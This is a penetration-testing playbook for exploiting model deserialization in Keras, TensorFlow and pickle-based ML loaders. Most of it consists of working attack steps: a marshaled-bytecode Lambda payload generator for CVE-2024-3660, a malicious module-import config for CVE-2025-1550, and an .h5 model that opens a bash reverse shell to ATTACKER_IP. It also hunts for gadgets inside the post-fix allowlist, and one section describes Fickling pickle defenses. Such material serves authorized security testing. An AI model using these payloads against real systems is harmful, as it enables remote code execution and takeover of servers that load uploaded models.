## Keras/ML Model Deserialization Field Playbook

### Triage: identify the deserialization path before choosing a technique

**When to use:** Any engagement where a target ingests uploaded model artifacts (`.keras`, `.h5`, `.pt`, `.pth`, `.ckpt`, `.joblib`, `.pkl`) or exposes an API that accepts model paths.

Actions:

1. Identify the runtime and versions on the target.
   ```bash
   python -c "import keras,sys; print('keras', keras.__version__, 'py', sys.version)"
   python -c "import tensorflow as tf; print('tf', tf.__version__)"
   pip list | grep -Ei "keras|tensorflow|torch|joblib|safetensors|fickling|huggingface"
   ```
2. Determine whether the artifact is a native Keras v3 archive or a legacy HDF5 container.
   ```bash
   file target.keras target.h5
   unzip -l target.keras
   ```
3. A `.keras` file is a ZIP; extract and read `config.json` — it is the primary attack surface.
   ```bash
   mkdir -p x && cd x && unzip -o ../target.keras
   python -m json.tool config.json | head -100
   ```
4. Extract the class/module inventory to spot import-controlled or callable-controlled nodes.
   ```bash
   grep -o '"module": *"[^"]*"' config.json | sort -u
   grep -o '"class_name": *"[^"]*"' config.json | sort -u
   ```
5. Select the technique from the version matrix below.

| Vector | Affected versions | Fixed/mitigated in |
|---|---|---|
| Legacy Lambda marshaled-bytecode RCE | loaders that accept legacy formats without safe-mode enforcement (TF-Keras / Keras < 2.13 behavior) | Keras 2.13+ `safe_mode=True` on native v3 |
| Arbitrary module import via `_retrieve_class_or_fn` | Keras 3.0.0 – 3.8.x | Keras >= 3.9 (module allowlist, safe mode default, type checks) |
| Legacy `.h5` Lambda RCE on TF-Keras | TensorFlow-Keras stacks still accepting `.h5` | Upgrade path / loader hardening |
| Pickle opcode RCE (`.pt`, `.joblib`, `.pkl`) | any stack calling `torch.load` / `joblib.load` | Fickling ML allowlist hooks, SafeTensors |

---

### CVE-2024-3660 — Lambda-layer bytecode RCE (native `.keras`)

**When to use:** The target runs Keras < 2.13, loads legacy formats, or a loader that permits `safe_mode=False` for Lambda deserialization.

Root cause: `func_load()` base64-decodes the `code` field, calls `marshal.loads()`, and builds a `FunctionType`. The reconstructed function's bytecode executes on Lambda invocation.

1. Confirm the loader does not enforce safe mode, or that the user opted out.
   ```bash
   grep -rn "safe_mode" target_app/ | head -20
   grep -rn "load_model\|keras.models" target_app/ | head -20
   ```
2. Build a config where the Lambda carries a `__lambda__` object with base64 marshaled code in `code`.
   ```
   {
   "module": "keras.layers",
   "class_name": "Lambda",
   "config": {
   "name": "exploit_lambda",
   "function": {
   "class_name": "__lambda__",
   "config": {
   "code": " ",
   "defaults": null,
   "closure": null
   }
   }
   }
   }
   ```
3. Generate the `code` value locally with the victim's Python version.
   ```bash
   python3 - <<'PY'
   import base64, marshal
   code = compile("import os\nos.system('id')\n", "<x>", "exec")
   print(base64.b64encode(marshal.dumps(code)).decode())
   PY
   ```
4. Paste the value into `config.json`, repack, and deliver the archive to the ingestion endpoint.
   ```bash
   zip -r exploit.keras metadata.json config.json model.weights.h5
   ```
5. Expect execution when the Lambda layer is invoked (during `predict()` / `__call__`), not merely at load time — trigger a prediction on the target if it only loads and stores models.

---

### CVE-2025-1550 — Arbitrary module import (Keras 3.0.0–3.8.x)

**When to use:** Target runs Keras 3.0.0–3.8.x. Works even with `safe_mode=True`, because the flaw is in module resolution, not Lambda bytecode.

Root cause: `_retrieve_class_or_fn` calls `importlib.import_module(module)` on an attacker-controlled `module` string from `config.json`; import-time side effects fire.

1. Verify version and the vulnerable call site.
   ```bash
   python -c "import keras; print(keras.__version__)"
   python -c "import keras.saving.serialization as s, inspect; print(inspect.getsource(s._retrieve_class_or_fn))"
   ```
2. Supply an arbitrary module/class pair in `config.json`.
   ```
   {
   "module": "maliciouspkg",
   "class_name": "Danger",
   "config": {"arg": "val"}
   }
   ```
3. Preconditions: the module must be importable by the server's interpreter (on `PYTHONPATH`, in site-packages, or reachable via a writable directory on `sys.path`). Stage it via a `.pth` file or an installed package when local file write is available.
4. Observe import-time side effects (file drop, network callback, DNS) rather than a returned object — the loader continues to `from_config`/constructor calls afterward.
5. Confirm remediation in Keras >= 3.9: imports restricted to `keras`, `keras_hub`, `keras_cv`, `keras_nlp`; `safe_mode=True` default; deserialized objects must match expected types.

---

### Legacy TensorFlow-Keras `.h5` Lambda RCE

**When to use:** Target uses TensorFlow-Keras and still accepts `.h5` uploads, or loads legacy HDF5 saves without safe-mode enforcement.

Preconditions: upload path to a model that the server later loads or runs inference on; victim stack pinned to a matching TF/Keras/Python.

1. Replicate the target runtime.
   ```bash
   docker run --rm -it python:3.8-slim bash
   pip install tensorflow-cpu==2.13.1
   ```
2. Generate the malicious HDF5 model (payload verbatim).
   ```python
   import tensorflow as tf

   def exploit(x):
   import os
   os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
   return x

   m = tf.keras.Sequential()
   m.add(tf.keras.layers.Input(shape=(64,)))
   m.add(tf.keras.layers.Lambda(exploit))
   m.compile()
   m.save("exploit.h5") # legacy HDF5 container
   ```
3. Validate execution with a benign side effect first.
   ```python
   import os
   os.system("ping -c 1 YOUR_IP")
   ```
   ```bash
   sudo tcpdump -i any icmp
   ```
4. Switch to the reverse shell only after the ICMP confirmation succeeds.
5. Account for repeat invocation: the payload may execute on every prediction. Make side effects idempotent and prefer a re-entrancy guard (marker file / lock).
6. Match serialization expectations exactly; a version mismatch yields a load error instead of execution. Confirm both sides report the same TF/Keras/Python.

---

### Post-fix gadget hunting inside the Keras allowlist

**When to use:** Target is on Keras >= 3.9 with the module allowlist active and you need execution, import-time, or file/network side effects without leaving the allowlist.

1. Enumerate candidate callables and rank by side-effect surface.
   ```bash
   python3 - <<'PY'
   import importlib, inspect
   for m in ("keras", "keras_hub", "keras_cv", "keras_nlp"):
       try:
           mod = importlib.import_module(m)
       except Exception:
           continue
       for name, obj in vars(mod).items():
           if callable(obj) and getattr(obj, "__module__", "").split(".")[0] in {"keras","keras_hub","keras_cv","keras_nlp"}:
               print(m, name)
   PY
   ```
2. Prioritize symbols touching the filesystem, network, subprocess, or environment.
   ```bash
   python3 - <<'PY'
   import keras.utils, inspect
   print(inspect.signature(keras.utils.get_file))
   print(inspect.getsource(keras.utils.get_file))
   PY
   ```
3. Candidate Lambda configuration (test the call signature before relying on it).
   ```
   {
   "module": "keras.layers",
   "class_name": "Lambda",
   "config": {
   "name": "dl",
   "function": {
   "module": "keras.utils",
   "class_name": "get_file",
   "config": null,
   "registered_name": null
   },
   "arguments": {
   "origin": "https://example.com/artifact.bin",
   "cache_dir": "/tmp/keras-cache"
   }
   }
   }
   ```
4. Known limitation: `Lambda.call()` passes the model input as the first positional argument and the configured `arguments` as keyword arguments. For `get_file` that positional value fills `fname`, so a tensor/path mismatch aborts before any download. Test this candidate in a controlled harness; do not treat it as a guaranteed gadget.
5. Verify the download landed.
   ```bash
   ls -la /tmp/keras-cache
   find /tmp/keras-cache -type f -newermt "-10 minutes"
   ```
6. Re-run the same enumeration against every module on the target's allowlist, since the list is version- and distribution-specific.

---

### Pickle-based ML model deserialization: import allowlisting with Fickling

**When to use:** The target loads `.pt`/`.pth`/`.ckpt`, joblib/scikit-learn artifacts, or any pickle-bearing model via `torch.load`, `joblib.load`, `pickle.load`. Distinct from the Keras Lambda path, which uses marshaled bytecode, not pickle.

1. Confirm the pickle surface.
   ```bash
   grep -rn "torch.load\|joblib.load\|pickle.load\|from_pretrained" target_app/ | head -30
   find . -maxdepth 3 \( -name "*.pt" -o -name "*.pth" -o -name "*.ckpt" -o -name "*.joblib" -o -name "*.pkl" \) | head -50
   ```
2. Install Fickling.
   ```bash
   pip install fickling
   ```
3. Activate the global hooks as early as possible in process startup so framework loads are checked.
   ```python
   import fickling
   # Sets global hooks on the stdlib pickle module
   fickling.hook.activate_safe_ml_environment()
   ```
4. Scope a trusted load by temporarily disabling hooks.
   ```python
   fickling.hook.deactivate_safe_ml_environment()
   # ... load fully trusted files only ...
   fickling.hook.activate_safe_ml_environment()
   ```
5. Extend the allowlist after reviewing the blocked symbols.
   ```python
   fickling.hook.activate_safe_ml_environment(also_allow=[
   "package.subpackage.safe_symbol",
   "another.safe.import",
   ])
   ```
6. Use the granular runtime guards instead of global hooks when needed.
   ```python
   fickling.always_check_safety()          # enforce checks for all pickle.load()
   ```
   ```python
   with fickling.check_safety():           # scoped enforcement
       model = torch.load("model.pt")
   ```
7. One-off checks.
   ```python
   fickling.load(path)
   fickling.is_likely_safe(path)
   ```
8. Audit the allowlist criteria when reviewing candidate symbols — a symbol is acceptable only if it simultaneously: does not execute or cause execution (no code objects, shelling out, hooks); does not get/set arbitrary attributes or items; does not import or obtain references to other Python objects from the pickle VM; does not trigger any secondary deserializer (marshal, nested pickle), even indirectly.
9. Prefer non-pickle formats where the ecosystem allows it (e.g. SafeTensors). If pickle must be accepted, run loaders least-privilege, without network egress, under the allowlist.

---

### Gadget discovery and validation loop

**When to use:** After you identify a promising callable, you need a repeatable way to prove side effects without destabilizing the target.

1. Build the candidate config in isolation, not against the live target.
   ```bash
   mkdir -p lab && cd lab && cp ../metadata.json ../model.weights.h5 . 2>/dev/null
   ```
2. Load the crafted archive locally with the victim stack to confirm the call path.
   ```bash
   python3 -c "import keras; m=keras.models.load_model('exploit.keras', safe_mode=False); print(type(m))"
   ```
3. Use harmless confirmation side effects before anything disruptive:
   ```bash
   touch /tmp/pwned
   getent hosts example.com
   ```
4. Record the exact trigger: load-time, `predict()`, `__call__`, or model export. Test each.
   ```bash
   python3 - <<'PY'
   import keras
   m = keras.models.load_model("exploit.keras")
   try:
       m.predict(None)
   except Exception as e:
       print("trigger err:", e)
   PY
   ```
5. Version-gate findings: re-run the gadget against the target's pinned Keras release before reporting, since the allowlist and safe-mode defaults change between minor versions.
